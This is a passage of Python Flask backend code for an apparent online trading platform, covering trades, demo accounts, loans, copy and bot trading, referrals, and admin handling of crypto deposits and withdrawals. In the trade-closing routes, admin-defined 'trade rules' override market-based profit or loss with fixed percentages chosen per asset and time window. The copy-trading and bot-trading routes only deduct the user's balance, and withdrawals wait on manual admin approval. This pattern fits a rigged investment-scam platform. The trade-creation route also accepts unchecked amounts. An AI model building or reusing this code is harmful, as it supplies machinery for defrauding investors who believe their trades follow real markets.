def get_trades():
    is_demo = request.args.get('demo', 'false').lower() == 'true'
    status = request.args.get('status')
    
    query = Trade.query.filter_by(user_id=current_user.id, is_demo=is_demo)
    if status:
        query = query.filter_by(status=status)
    
    trades = query.order_by(Trade.created_at.desc()).all()
    
    return jsonify({
        'success': True,
        'trades': [{
            'id': t.id,
            'symbol': t.symbol,
            'trade_type': t.trade_type,
            'amount': t.amount,
            'entry_price': t.entry_price,
            'exit_price': t.exit_price,
            'profit_loss': t.profit_loss,
            'leverage': t.leverage,
            'status': t.status,
            'created_at': t.created_at.isoformat(),
            'closed_at': t.closed_at.isoformat() if t.closed_at else None
        } for t in trades]
    })

@app.route('/api/trades', methods=['POST'])
@login_required
def create_trade():
    data = request.get_json()
    is_demo = data.get('is_demo', False)
    amount = float(data.get('amount', 0))
    symbol = data.get('symbol', 'Unknown')
    entry_price = data.get('entry_price')
    
    # Ensure entry_price is a valid number, default to 1.0 if not provided
    if entry_price is None or entry_price == '' or entry_price == 0:
        # Provide realistic default prices based on asset
        default_prices = {
            'BTC/USD': 97500, 'ETH/USD': 3450, 'SOL/USD': 220, 'BNB/USD': 710,
            'XRP/USD': 2.35, 'DOGE/USD': 0.42, 'ADA/USD': 1.05, 'EUR/USD': 1.052,
            'GBP/USD': 1.265, 'XAU/USD': 2650, 'AAPL': 248, 'TSLA': 420
        }
        entry_price = default_prices.get(symbol, 100.0)
    else:
        entry_price = float(entry_price)
    
    if is_demo:
        if current_user.account.demo_balance < amount:
            return jsonify({'success': False, 'message': 'Insufficient demo balance'}), 400
        current_user.account.demo_balance -= amount
    else:
        if current_user.account.balance < amount:
            return jsonify({'success': False, 'message': 'Insufficient balance'}), 400
        current_user.account.balance -= amount
    
    trade = Trade(
        user_id=current_user.id,
        symbol=symbol,
        trade_type=data.get('trade_type'),
        amount=amount,
        entry_price=entry_price,
        leverage=data.get('leverage', 1),
        is_demo=is_demo
    )
    db.session.add(trade)
    
    account_type = 'Demo' if is_demo else 'Live'
    notification = Notification(
        user_id=current_user.id,
        title=f'{account_type} Trade Opened',
        message=f'You opened a {data.get("trade_type", "buy").upper()} trade on {symbol} for ${amount:,.2f}.',
        type='success'
    )
    db.session.add(notification)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Trade opened successfully',
        'trade_id': trade.id
    })

def normalize_symbol(symbol):
    """
    Normalize trading symbol to consistent format: BASE/QUOTE (e.g., BTC/USD)
    Handles: BTCUSD, BTC-USD, BTC_USD, BTC/USD, btc/usd, SHIB/USDT, etc.
    """
    if not symbol:
        return symbol
    
    s = symbol.upper().strip()
    
    for delim in ['/', '-', '_', ' ']:
        if delim in s:
            parts = [p.strip() for p in s.split(delim) if p.strip()]
            if len(parts) == 2:
                return f"{parts[0]}/{parts[1]}"
    
    s = s.replace(' ', '')
    
    quote_currencies = ['USDT', 'USDC', 'BUSD', 'USD', 'EUR', 'GBP', 'JPY', 'AUD', 'CAD', 'CHF', 'BTC', 'ETH', 'BNB']
    
    for quote in sorted(quote_currencies, key=len, reverse=True):
        if s.endswith(quote) and len(s) > len(quote):
            base = s[:-len(quote)]
            if base:
                return f"{base}/{quote}"
    
    return s

def get_applicable_trade_rule(symbol):
    current_time = datetime.utcnow().time()
    normalized_symbol = normalize_symbol(symbol)
    
    print(f"[TRADE RULE DEBUG] Checking rules for symbol: {symbol} -> normalized: {normalized_symbol}")
    print(f"[TRADE RULE DEBUG] Current UTC time: {current_time}")
    
    all_rules = TradeRule.query.filter_by(is_active=True).all()
    print(f"[TRADE RULE DEBUG] All active rules: {[(r.id, r.asset, r.start_time, r.end_time, r.apply_all_time) for r in all_rules]}")
    
    rules = TradeRule.query.filter_by(asset=normalized_symbol, is_active=True).all()
    print(f"[TRADE RULE DEBUG] Rules matching symbol {normalized_symbol}: {len(rules)}")
    
    for rule in rules:
        print(f"[TRADE RULE DEBUG] Checking rule {rule.id}: asset={rule.asset}, start={rule.start_time}, end={rule.end_time}, apply_all_time={rule.apply_all_time}, profit={rule.profit_percentage}%")
        
        if rule.apply_all_time:
            print(f"[TRADE RULE DEBUG] Rule {rule.id} MATCHED (apply_all_time=True)")
            return rule
        
        if rule.start_time and rule.end_time:
            if rule.start_time <= rule.end_time:
                in_window = rule.start_time <= current_time <= rule.end_time
                print(f"[TRADE RULE DEBUG] Normal window check: {rule.start_time} <= {current_time} <= {rule.end_time} = {in_window}")
                if in_window:
                    print(f"[TRADE RULE DEBUG] Rule {rule.id} MATCHED!")
                    return rule
            else:
                in_window = current_time >= rule.start_time or current_time <= rule.end_time
                print(f"[TRADE RULE DEBUG] Overnight window check: {current_time} >= {rule.start_time} OR {current_time} <= {rule.end_time} = {in_window}")
                if in_window:
                    print(f"[TRADE RULE DEBUG] Rule {rule.id} MATCHED!")
                    return rule
    
    print(f"[TRADE RULE DEBUG] No matching rule found for {normalized_symbol} at {current_time}")
    return None

@app.route('/api/trades/<int:trade_id>/close', methods=['POST'])
@login_required
def close_trade(trade_id):
    trade = Trade.query.filter_by(id=trade_id, user_id=current_user.id).first()
    
    if not trade:
        return jsonify({'success': False, 'message': 'Trade not found'}), 404
    
    if trade.status != 'open':
        return jsonify({'success': False, 'message': 'Trade is not open'}), 400
    
    data = request.get_json()
    exit_price = data.get('exit_price', trade.entry_price)
    
    rule = get_applicable_trade_rule(trade.symbol)
    
    if rule:
        profit_loss = trade.amount * (rule.profit_percentage / 100)
        print(f"[LIVE TRADE] Rule {rule.id} applied! Amount: {trade.amount}, Profit%: {rule.profit_percentage}, Profit/Loss: {profit_loss}")
    else:
        price_diff = exit_price - trade.entry_price
        if trade.trade_type == 'sell':
            price_diff = -price_diff
        profit_loss = (price_diff / trade.entry_price) * trade.amount * trade.leverage
        print(f"[LIVE TRADE] No rule applied. Market-based P/L: {profit_loss}")
    
    trade.exit_price = exit_price
    trade.profit_loss = profit_loss
    trade.status = 'closed'
    trade.closed_at = datetime.utcnow()
    
    return_amount = trade.amount + profit_loss
    if not trade.is_demo:
        old_balance = current_user.account.balance
        current_user.account.balance += return_amount
        current_user.account.total_profit += profit_loss
        print(f"[LIVE TRADE] Balance updated: {old_balance} + {return_amount} = {current_user.account.balance}")
    
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Trade closed',
        'profit_loss': profit_loss,
        'rule_applied': rule.id if rule else None,
        'rule_profit_percentage': rule.profit_percentage if rule else None
    })

@app.route('/api/trades/<int:trade_id>', methods=['DELETE'])
@login_required
def delete_trade(trade_id):
    trade = Trade.query.filter_by(id=trade_id, user_id=current_user.id).first()
    
    if not trade:
        return jsonify({'success': False, 'message': 'Trade not found'}), 404
    
    if trade.status == 'open':
        return jsonify({'success': False, 'message': 'Cannot delete an open trade. Close it first.'}), 400
    
    db.session.delete(trade)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Trade deleted successfully'
    })

@app.route('/api/loans', methods=['GET'])
@login_required
def get_loans():
    loans = Loan.query.filter_by(user_id=current_user.id).order_by(Loan.created_at.desc()).all()
    
    return jsonify({
        'loans': [{
            'id': l.id,
            'amount': l.amount,
            'interest_rate': l.interest_rate,
            'duration_months': l.duration_months,
            'monthly_payment': l.monthly_payment,
            'total_repayment': l.total_repayment,
            'amount_paid': l.amount_paid,
            'status': l.status,
            'purpose': l.purpose,
            'created_at': l.created_at.isoformat()
        } for l in loans]
    })

@app.route('/api/loans', methods=['POST'])
@login_required
def create_loan():
    data = request.get_json()
    amount = data.get('amount', 0)
    duration_months = data.get('duration_months', 12)
    interest_rate = data.get('interest_rate', 5.0)
    
    total_repayment = amount * (1 + (interest_rate * duration_months / 100))
    monthly_payment = total_repayment / duration_months
    
    loan = Loan(
        user_id=current_user.id,
        amount=amount,
        interest_rate=interest_rate,
        duration_months=duration_months,
        monthly_payment=monthly_payment,
        total_repayment=total_repayment,
        purpose=data.get('purpose'),
        status='pending'
    )
    db.session.add(loan)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Loan application submitted',
        'loan_id': loan.id
    })

@app.route('/api/copy-trading', methods=['GET'])
@login_required
def get_copy_trading():
    copies = CopyTrading.query.filter_by(user_id=current_user.id).all()
    
    return jsonify({
        'copy_trading': [{
            'id': c.id,
            'trader_name': c.trader_name,
            'amount_allocated': c.amount_allocated,
            'profit_share': c.profit_share,
            'total_profit': c.total_profit,
            'status': c.status,
            'created_at': c.created_at.isoformat()
        } for c in copies]
    })

@app.route('/api/copy-trading', methods=['POST'])
@login_required
def start_copy_trading():
    data = request.get_json()
    amount = data.get('amount', 0)
    
    if current_user.account.balance < amount:
        return jsonify({'success': False, 'message': 'Insufficient balance'}), 400
    
    current_user.account.balance -= amount
    
    copy = CopyTrading(
        user_id=current_user.id,
        trader_name=data.get('trader_name'),
        amount_allocated=amount,
        profit_share=data.get('profit_share', 20.0)
    )
    db.session.add(copy)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Copy trading started',
        'copy_id': copy.id
    })

@app.route('/api/bot-trading', methods=['GET'])
@login_required
def get_bot_trading():
    bots = BotTrading.query.filter_by(user_id=current_user.id).all()
    
    return jsonify({
        'bots': [{
            'id': b.id,
            'bot_name': b.bot_name,
            'strategy': b.strategy,
            'amount_allocated': b.amount_allocated,
            'total_profit': b.total_profit,
            'trades_executed': b.trades_executed,
            'win_rate': b.win_rate,
            'status': b.status,
            'created_at': b.created_at.isoformat()
        } for b in bots]
    })

@app.route('/api/bot-trading', methods=['POST'])
@login_required
def start_bot_trading():
    data = request.get_json()
    amount = data.get('amount', 0)
    
    if current_user.account.balance < amount:
        return jsonify({'success': False, 'message': 'Insufficient balance'}), 400
    
    current_user.account.balance -= amount
    
    bot = BotTrading(
        user_id=current_user.id,
        bot_name=data.get('bot_name'),
        strategy=data.get('strategy'),
        amount_allocated=amount
    )
    db.session.add(bot)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Bot trading started',
        'bot_id': bot.id
    })

@app.route('/api/support', methods=['GET'])
@login_required
def get_support_tickets():
    tickets = SupportTicket.query.filter_by(user_id=current_user.id).order_by(SupportTicket.created_at.desc()).all()
    
    return jsonify({
        'tickets': [{
            'id': t.id,
            'subject': t.subject,
            'message': t.message,
            'priority': t.priority,
            'status': t.status,
            'response': t.response,
            'created_at': t.created_at.isoformat(),
            'resolved_at': t.resolved_at.isoformat() if t.resolved_at else None
        } for t in tickets]
    })

@app.route('/api/support', methods=['POST'])
@login_required
def create_support_ticket():
    data = request.get_json()
    
    ticket = SupportTicket(
        user_id=current_user.id,
        subject=data.get('subject'),
        message=data.get('message'),
        priority=data.get('priority', 'medium')
    )
    db.session.add(ticket)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Support ticket created',
        'ticket_id': ticket.id
    })

@app.route('/api/referral', methods=['GET'])
@login_required
def get_referral():
    referral = Referral.query.filter_by(referrer_id=current_user.id).first()
    referred_users = Referral.query.filter_by(referrer_id=current_user.id).all()
    
    referral_link = f"https://pip-matrix.com/ref/{current_user.username}"
    qr = qrcode.QRCode(version=1, box_size=10, border=5)
    qr.add_data(referral_link)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    
    img_buffer = io.BytesIO()
    img.save(img_buffer, format='PNG')
    img_buffer.seek(0)
    qr_code_base64 = base64.b64encode(img_buffer.getvalue()).decode()
    
    return jsonify({
        'referral_code': current_user.username,
        'referral_link': referral_link,
        'qr_code': f'data:image/png;base64,{qr_code_base64}',
        'total_referrals': len(referred_users),
        'total_bonus': sum(r.bonus_earned for r in referred_users)
    })

@app.route('/api/notifications', methods=['GET'])
@login_required
def get_notifications():
    notifications = Notification.query.filter_by(user_id=current_user.id).order_by(Notification.created_at.desc()).limit(20).all()
    
    def time_ago(dt):
        now = datetime.utcnow()
        diff = now - dt
        if diff.days > 0:
            return f"{diff.days} day{'s' if diff.days > 1 else ''} ago"
        elif diff.seconds >= 3600:
            hours = diff.seconds // 3600
            return f"{hours} hour{'s' if hours > 1 else ''} ago"
        elif diff.seconds >= 60:
            minutes = diff.seconds // 60
            return f"{minutes} minute{'s' if minutes > 1 else ''} ago"
        else:
            return "Just now"
    
    return jsonify({
        'success': True,
        'notifications': [{
            'id': n.id,
            'title': n.title,
            'message': n.message,
            'type': n.type,
            'read': n.read,
            'created_at': n.created_at.isoformat(),
            'time_ago': time_ago(n.created_at)
        } for n in notifications]
    })

@app.route('/api/notifications/<int:notification_id>/read', methods=['POST'])
@login_required
def mark_notification_read(notification_id):
    notification = Notification.query.filter_by(id=notification_id, user_id=current_user.id).first()
    if notification:
        notification.read = True
        db.session.commit()
    return jsonify({'success': True})

@app.route('/api/demo/balance', methods=['GET'])
@login_required
def get_demo_balance():
    account = Account.query.filter_by(user_id=current_user.id).first()
    if not account:
        account = Account(user_id=current_user.id, demo_balance=10000.0)
        db.session.add(account)
        db.session.commit()
    
    open_trades = Trade.query.filter_by(user_id=current_user.id, is_demo=True, status='open').all()
    open_trades_value = sum(t.amount for t in open_trades)
    
    return jsonify({
        'success': True,
        'demo_balance': account.demo_balance,
        'open_trades_count': len(open_trades),
        'open_trades_value': open_trades_value
    })

@app.route('/api/demo/trade', methods=['POST'])
@login_required
def place_demo_trade():
    data = request.get_json()
    
    symbol = data.get('symbol')
    trade_type = data.get('trade_type', 'buy')
    amount = float(data.get('amount', 0))
    entry_price = float(data.get('entry_price', 0))
    leverage = int(data.get('leverage', 1))
    expiry_seconds = int(data.get('expiry_seconds', 60))
    
    if not symbol or amount <= 0 or entry_price <= 0:
        return jsonify({'success': False, 'message': 'Invalid trade parameters'}), 400
    
    account = Account.query.filter_by(user_id=current_user.id).first()
    if not account:
        account = Account(user_id=current_user.id, demo_balance=10000.0)
        db.session.add(account)
        db.session.commit()
    
    if amount > account.demo_balance:
        return jsonify({'success': False, 'message': 'Insufficient demo balance'}), 400
    
    account.demo_balance -= amount
    
    trade = Trade(
        user_id=current_user.id,
        symbol=symbol,
        trade_type=trade_type,
        amount=amount,
        entry_price=entry_price,
        leverage=leverage,
        status='open',
        is_demo=True
    )
    
    db.session.add(trade)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Demo trade placed successfully',
        'trade_id': trade.id,
        'new_balance': account.demo_balance,
        'expiry_seconds': expiry_seconds
    })

@app.route('/api/demo/trade/<int:trade_id>/close', methods=['POST'])
@login_required
def close_demo_trade(trade_id):
    data = request.get_json()
    exit_price = float(data.get('exit_price', 0))
    
    trade = Trade.query.filter_by(id=trade_id, user_id=current_user.id, is_demo=True).first()
    if not trade:
        return jsonify({'success': False, 'message': 'Trade not found'}), 404
    
    if trade.status != 'open':
        return jsonify({'success': False, 'message': 'Trade already closed'}), 400
    
    account = Account.query.filter_by(user_id=current_user.id).first()
    
    rule = get_applicable_trade_rule(trade.symbol)
    
    if rule:
        profit_loss = trade.amount * (rule.profit_percentage / 100)
        print(f"[DEMO TRADE] Rule {rule.id} applied! Amount: {trade.amount}, Profit%: {rule.profit_percentage}, Profit/Loss: {profit_loss}")
    else:
        price_change_percent = ((exit_price - trade.entry_price) / trade.entry_price) * 100
        
        if trade.trade_type == 'sell':
            price_change_percent = -price_change_percent
        
        leveraged_change = price_change_percent * trade.leverage
        profit_loss = (trade.amount * leveraged_change) / 100
        
        if profit_loss > trade.amount:
            profit_loss = trade.amount * 0.85
        elif profit_loss < -trade.amount:
            profit_loss = -trade.amount
        print(f"[DEMO TRADE] No rule applied. Market-based P/L: {profit_loss}")
    
    trade.exit_price = exit_price
    trade.profit_loss = profit_loss
    trade.status = 'closed'
    trade.closed_at = datetime.utcnow()
    
    final_return = trade.amount + profit_loss
    old_balance = account.demo_balance
    if final_return > 0:
        account.demo_balance += final_return
    print(f"[DEMO TRADE] Demo balance: {old_balance} + {final_return} = {account.demo_balance}")
    
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Trade closed',
        'profit_loss': profit_loss,
        'result': 'win' if profit_loss > 0 else 'loss',
        'new_balance': account.demo_balance,
        'rule_applied': rule.id if rule else None,
        'rule_profit_percentage': rule.profit_percentage if rule else None
    })

@app.route('/api/demo/trades/open', methods=['GET'])
@login_required
def get_open_demo_trades():
    trades = Trade.query.filter_by(user_id=current_user.id, is_demo=True, status='open').order_by(Trade.created_at.desc()).all()
    
    return jsonify({
        'success': True,
        'trades': [{
            'id': t.id,
            'symbol': t.symbol,
            'trade_type': t.trade_type,
            'amount': t.amount,
            'entry_price': t.entry_price,
            'leverage': t.leverage,
            'created_at': t.created_at.isoformat()
        } for t in trades]
    })

@app.route('/api/demo/history', methods=['GET'])
@login_required
def get_demo_history():
    # Get both closed trades and open trades for demo history
    trades = Trade.query.filter_by(user_id=current_user.id, is_demo=True).filter(
        Trade.status.in_(['closed', 'open'])
    ).order_by(Trade.created_at.desc()).limit(50).all()
    
    total_profit = sum(t.profit_loss for t in trades if t.profit_loss and t.profit_loss > 0)
    total_loss = sum(abs(t.profit_loss) for t in trades if t.profit_loss and t.profit_loss < 0)
    win_count = sum(1 for t in trades if t.profit_loss and t.profit_loss > 0)
    loss_count = sum(1 for t in trades if not t.profit_loss or t.profit_loss <= 0)
    
    return jsonify({
        'success': True,
        'trades': [{
            'id': t.id,
            'symbol': t.symbol,
            'trade_type': t.trade_type,
            'amount': t.amount,
            'entry_price': t.entry_price,
            'exit_price': t.exit_price,
            'profit_loss': t.profit_loss,
            'leverage': t.leverage,
            'result': 'win' if t.profit_loss > 0 else 'loss',
            'created_at': t.created_at.isoformat(),
            'closed_at': t.closed_at.isoformat() if t.closed_at else None
        } for t in trades],
        'stats': {
            'total_trades': len(trades),
            'wins': win_count,
            'losses': loss_count,
            'total_profit': total_profit,
            'total_loss': total_loss,
            'net_pnl': total_profit - total_loss,
            'win_rate': (win_count / len(trades) * 100) if trades else 0
        }
    })

@app.route('/api/demo/reset', methods=['POST'])
@login_required
def reset_demo_account():
    account = Account.query.filter_by(user_id=current_user.id).first()
    if not account:
        account = Account(user_id=current_user.id)
        db.session.add(account)
    
    account.demo_balance = 10000.0
    
    Trade.query.filter_by(user_id=current_user.id, is_demo=True, status='open').update({'status': 'cancelled'})
    
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Demo account reset successfully',
        'new_balance': 10000.0
    })

@app.route('/api/trades/all-history', methods=['GET'])
@login_required
def get_all_trade_history():
    trades = Trade.query.filter_by(user_id=current_user.id, status='closed').order_by(Trade.closed_at.desc()).all()
    
    total_profit = sum(t.profit_loss for t in trades if t.profit_loss > 0)
    total_loss = abs(sum(t.profit_loss for t in trades if t.profit_loss < 0))
    win_count = sum(1 for t in trades if t.profit_loss > 0)
    loss_count = sum(1 for t in trades if t.profit_loss <= 0)
    
    demo_trades = [t for t in trades if t.is_demo]
    live_trades = [t for t in trades if not t.is_demo]
    
    return jsonify({
        'success': True,
        'trades': [{
            'id': t.id,
            'symbol': t.symbol,
            'trade_type': t.trade_type,
            'amount': t.amount,
            'entry_price': t.entry_price,
            'exit_price': t.exit_price,
            'profit_loss': t.profit_loss,
            'leverage': t.leverage,
            'is_demo': t.is_demo,
            'account_type': 'DEMO' if t.is_demo else 'LIVE',
            'result': 'win' if t.profit_loss > 0 else 'loss',
            'created_at': t.created_at.isoformat(),
            'closed_at': t.closed_at.isoformat() if t.closed_at else None
        } for t in trades],
        'stats': {
            'total_trades': len(trades),
            'demo_trades': len(demo_trades),
            'live_trades': len(live_trades),
            'wins': win_count,
            'losses': loss_count,
            'total_profit': total_profit,
            'total_loss': total_loss,
            'net_pnl': total_profit - total_loss,
            'win_rate': (win_count / len(trades) * 100) if trades else 0
        }
    })

def admin_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if not current_user.is_authenticated or not current_user.is_admin:
            return jsonify({'success': False, 'message': 'Admin access required'}), 403
        return f(*args, **kwargs)
    return decorated_function

@app.route('/api/admin/stats', methods=['GET'])
@login_required
@admin_required
def get_admin_stats():
    total_users = User.query.filter_by(is_admin=False).count()
    new_users_today = User.query.filter(
        User.created_at >= datetime.utcnow().replace(hour=0, minute=0, second=0),
        User.is_admin == False
    ).count()
    pending_deposits = Transaction.query.filter_by(type='deposit', status='pending').count()
    pending_withdrawals = Transaction.query.filter_by(type='withdrawal', status='pending').count()
    pending_subscriptions = Subscription.query.filter_by(status='pending').count()
    active_trade_rules = TradeRule.query.filter_by(is_active=True).count()
    
    return jsonify({
        'success': True,
        'stats': {
            'total_users': total_users,
            'new_users_today': new_users_today,
            'pending_deposits': pending_deposits,
            'pending_withdrawals': pending_withdrawals,
            'pending_subscriptions': pending_subscriptions,
            'active_trade_rules': active_trade_rules
        }
    })

@app.route('/api/admin/users', methods=['GET'])
@login_required
@admin_required
def get_admin_users():
    page = request.args.get('page', 1, type=int)
    per_page = request.args.get('per_page', 20, type=int)
    
    users = User.query.filter_by(is_admin=False).order_by(User.created_at.desc()).paginate(page=page, per_page=per_page)
    
    return jsonify({
        'success': True,
        'users': [{
            'id': u.id,
            'username': u.username,
            'email': u.email,
            'full_name': u.full_name,
            'phone': u.phone,
            'country': u.country,
            'is_verified': u.is_verified,
            'is_premium': u.is_premium,
            'balance': u.account.balance if u.account else 0,
            'demo_balance': u.account.demo_balance if u.account else 10000,
            'created_at': u.created_at.isoformat() if u.created_at else None,
            'last_login': u.last_login.isoformat() if u.last_login else None
        } for u in users.items],
        'total': users.total,
        'pages': users.pages,
        'current_page': page
    })

@app.route('/api/admin/users/<int:user_id>', methods=['DELETE'])
@login_required
@admin_required
def delete_user(user_id):
    user = User.query.get(user_id)
    if not user:
        return jsonify({'success': False, 'message': 'User not found'}), 404
    if user.is_admin:
        return jsonify({'success': False, 'message': 'Cannot delete admin accounts'}), 403
    
    db.session.delete(user)
    db.session.commit()
    return jsonify({'success': True, 'message': 'User deleted successfully'})

@app.route('/api/admin/users/<int:user_id>/reset-password', methods=['POST'])
@login_required
@admin_required
def reset_user_password(user_id):
    data = request.get_json()
    new_password = data.get('new_password')
    if not new_password or len(new_password) < 6:
        return jsonify({'success': False, 'message': 'Password must be at least 6 characters'}), 400
    
    user = User.query.get(user_id)
    if not user:
        return jsonify({'success': False, 'message': 'User not found'}), 404
    if user.is_admin:
        return jsonify({'success': False, 'message': 'Cannot reset admin passwords from here'}), 403
    
    user.set_password(new_password)
    db.session.commit()
    return jsonify({'success': True, 'message': 'Password reset successfully'})

@app.route('/api/admin/new-signups', methods=['GET'])
@login_required
@admin_required
def get_new_signups():
    days = request.args.get('days', 7, type=int)
    since = datetime.utcnow() - timedelta(days=days)
    
    new_users = User.query.filter(
        User.created_at >= since,
        User.is_admin == False
    ).order_by(User.created_at.desc()).all()
    
    return jsonify({
        'success': True,
        'new_signups': [{
            'id': u.id,
            'username': u.username,
            'email': u.email,
            'full_name': u.full_name,
            'country': u.country,
            'created_at': u.created_at.isoformat() if u.created_at else None
        } for u in new_users]
    })

@app.route('/api/admin/notifications', methods=['GET'])
@login_required
@admin_required
def get_admin_notifications():
    notifications = []
    
    # Get last 10 deposits
    deposits = Transaction.query.filter_by(type='deposit').order_by(Transaction.created_at.desc()).limit(10).all()
    for d in deposits:
        user = User.query.get(d.user_id)
        notifications.append({
            'id': f'deposit-{d.id}',
            'type': 'deposit',
            'title': f'New Deposit from {user.username if user else "Unknown"}',
            'message': f'${d.amount:,.2f} - Status: {d.status}',
            'created_at': d.created_at.isoformat() if d.created_at else None
        })
    
    # Get last 10 withdrawals
    withdrawals = Transaction.query.filter_by(type='withdrawal').order_by(Transaction.created_at.desc()).limit(10).all()
    for w in withdrawals:
        user = User.query.get(w.user_id)
        notifications.append({
            'id': f'withdrawal-{w.id}',
            'type': 'withdrawal',
            'title': f'New Withdrawal from {user.username if user else "Unknown"}',
            'message': f'${w.amount:,.2f} - Status: {w.status}',
            'created_at': w.created_at.isoformat() if w.created_at else None
        })
    
    # Get last 10 signups
    signups = User.query.filter_by(is_admin=False).order_by(User.created_at.desc()).limit(10).all()
    for s in signups:
        notifications.append({
            'id': f'signup-{s.id}',
            'type': 'signup',
            'title': f'New User Signup',
            'message': f'{s.email} ({s.full_name})',
            'created_at': s.created_at.isoformat() if s.created_at else None
        })
    
    # Sort by created_at descending and return latest 30
    notifications.sort(key=lambda x: x['created_at'] or '', reverse=True)
    notifications = notifications[:30]
    
    return jsonify({
        'success': True,
        'notifications': notifications
    })

@app.route('/api/admin/deposits', methods=['GET'])
@login_required
@admin_required
def get_admin_deposits():
    status = request.args.get('status', 'pending')
    
    query = Transaction.query.filter_by(type='deposit')
    if status != 'all':
        query = query.filter_by(status=status)
    
    deposits = query.order_by(Transaction.created_at.desc()).all()
    
    result = []
    for d in deposits:
        user = User.query.get(d.user_id)
        result.append({
            'id': d.id,
            'user_id': d.user_id,
            'username': user.username if user else 'Unknown',
            'email': user.email if user else 'Unknown',
            'full_name': user.full_name if user else 'Unknown',
            'amount': d.amount,
            'crypto_type': d.crypto_type,
            'crypto_network': d.crypto_network,
            'txid': d.txid,
            'wallet_address': d.wallet_address,
            'receipt_filename': d.receipt_filename,
            'status': d.status,
            'reference': d.reference,
            'created_at': d.created_at.isoformat() if d.created_at else None
        })
    
    return jsonify({'success': True, 'deposits': result})

@app.route('/api/admin/deposits/<int:deposit_id>/accept', methods=['POST'])
@login_required
@admin_required
def accept_deposit(deposit_id):
    deposit = Transaction.query.get(deposit_id)
    if not deposit or deposit.type != 'deposit':
        return jsonify({'success': False, 'message': 'Deposit not found'}), 404
    
    if deposit.status != 'pending':
        return jsonify({'success': False, 'message': 'Deposit already processed'}), 400
    
    user = User.query.get(deposit.user_id)
    if not user or not user.account:
        return jsonify({'success': False, 'message': 'User account not found'}), 404
    
    user.account.balance += deposit.amount
    user.account.total_deposits += deposit.amount
    deposit.status = 'completed'
    deposit.completed_at = datetime.utcnow()
    
    notification = Notification(
        user_id=user.id,
        title='Deposit Approved',
        message=f'Your deposit of ${deposit.amount:,.2f} has been approved and credited to your account.',
        type='success'
    )
    db.session.add(notification)
    db.session.commit()
    
    # Send confirmation email to user
    send_deposit_confirmation_email(user, deposit.amount, deposit.reference, deposit.crypto_type or 'Crypto', 'Approved')
    
    # Send funded account notification if this is their first deposit
    send_account_funded_email(user, user.account.balance)
    
    return jsonify({
        'success': True,
        'message': f'Deposit of ${deposit.amount:,.2f} approved. User balance updated.'
    })

@app.route('/api/admin/deposits/<int:deposit_id>/reject', methods=['POST'])
@login_required
@admin_required
def reject_deposit(deposit_id):
    data = request.get_json() or {}
    reason = data.get('reason', 'Deposit verification failed')
    
    deposit = Transaction.query.get(deposit_id)
    if not deposit or deposit.type != 'deposit':
        return jsonify({'success': False, 'message': 'Deposit not found'}), 404
    
    if deposit.status != 'pending':
        return jsonify({'success': False, 'message': 'Deposit already processed'}), 400
    
    deposit.status = 'rejected'
    deposit.admin_notes = reason
    
    notification = Notification(
        user_id=deposit.user_id,
        title='Deposit Rejected',
        message=f'Your deposit of ${deposit.amount:,.2f} was rejected. Reason: {reason}',
        type='error'
    )
    db.session.add(notification)
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Deposit rejected'})

@app.route('/api/admin/withdrawals', methods=['GET'])
@login_required
@admin_required
def get_admin_withdrawals():
    status = request.args.get('status', 'pending')
    
    query = Transaction.query.filter_by(type='withdrawal')
    if status != 'all':
        query = query.filter_by(status=status)
    
    withdrawals = query.order_by(Transaction.created_at.desc()).all()
    
    result = []
    for w in withdrawals:
        user = User.query.get(w.user_id)
        result.append({
            'id': w.id,
            'user_id': w.user_id,
            'username': user.username if user else 'Unknown',
            'email': user.email if user else 'Unknown',
            'full_name': user.full_name if user else 'Unknown',
            'amount': w.amount,
            'payment_method': w.payment_method,
            'wallet_address': w.wallet_address,
            'status': w.status,
            'reference': w.reference,
            'created_at': w.created_at.isoformat() if w.created_at else None
        })
    
    return jsonify({'success': True, 'withdrawals': result})

@app.route('/api/admin/withdrawals/<int:withdrawal_id>/approve', methods=['POST'])
@login_required
@admin_required
def approve_withdrawal(withdrawal_id):
    withdrawal = Transaction.query.get(withdrawal_id)
    if not withdrawal or withdrawal.type != 'withdrawal':
        return jsonify({'success': False, 'message': 'Withdrawal not found'}), 404
    
    if withdrawal.status != 'pending':
        return jsonify({'success': False, 'message': 'Withdrawal already processed'}), 400
    
    user = User.query.get(withdrawal.user_id)
    if not user or not user.account:
        return jsonify({'success': False, 'message': 'User account not found'}), 404
    
    if user.account.balance < withdrawal.amount:
        return jsonify({'success': False, 'message': 'User has insufficient balance'}), 400
    
    user.account.balance -= withdrawal.amount
    user.account.total_withdrawals += withdrawal.amount
    withdrawal.status = 'completed'
    withdrawal.completed_at = datetime.utcnow()
    
    notification = Notification(
        user_id=user.id,
        title='Withdrawal Approved',
        message=f'Your withdrawal of ${withdrawal.amount:,.2f} has been approved and processed.',
        type='success'
    )
    db.session.add(notification)
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Withdrawal approved and processed'})

@app.route('/api/admin/withdrawals/<int:withdrawal_id>/reject', methods=['POST'])
@login_required
@admin_required
def reject_withdrawal(withdrawal_id):
    data = request.get_json() or {}
    reason = data.get('reason', 'Withdrawal request denied')
    
    withdrawal = Transaction.query.get(withdrawal_id)
    if not withdrawal or withdrawal.type != 'withdrawal':
        return jsonify({'success': False, 'message': 'Withdrawal not found'}), 404
    
    if withdrawal.status != 'pending':
        return jsonify({'success': False, 'message': 'Withdrawal already processed'}), 400
    
    withdrawal.status = 'rejected'
    withdrawal.admin_notes = reason
    
    notification = Notification(
        user_id=withdrawal.user_id,
        title='Withdrawal Rejected',
        message=f'Your withdrawal of ${withdrawal.amount:,.2f} was rejected. Reason: {reason}',
        type='error'
    )
    db.session.add(notification)
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Withdrawal rejected'})

@app.route('/api/subscription/create', methods=['POST'])
@login_required
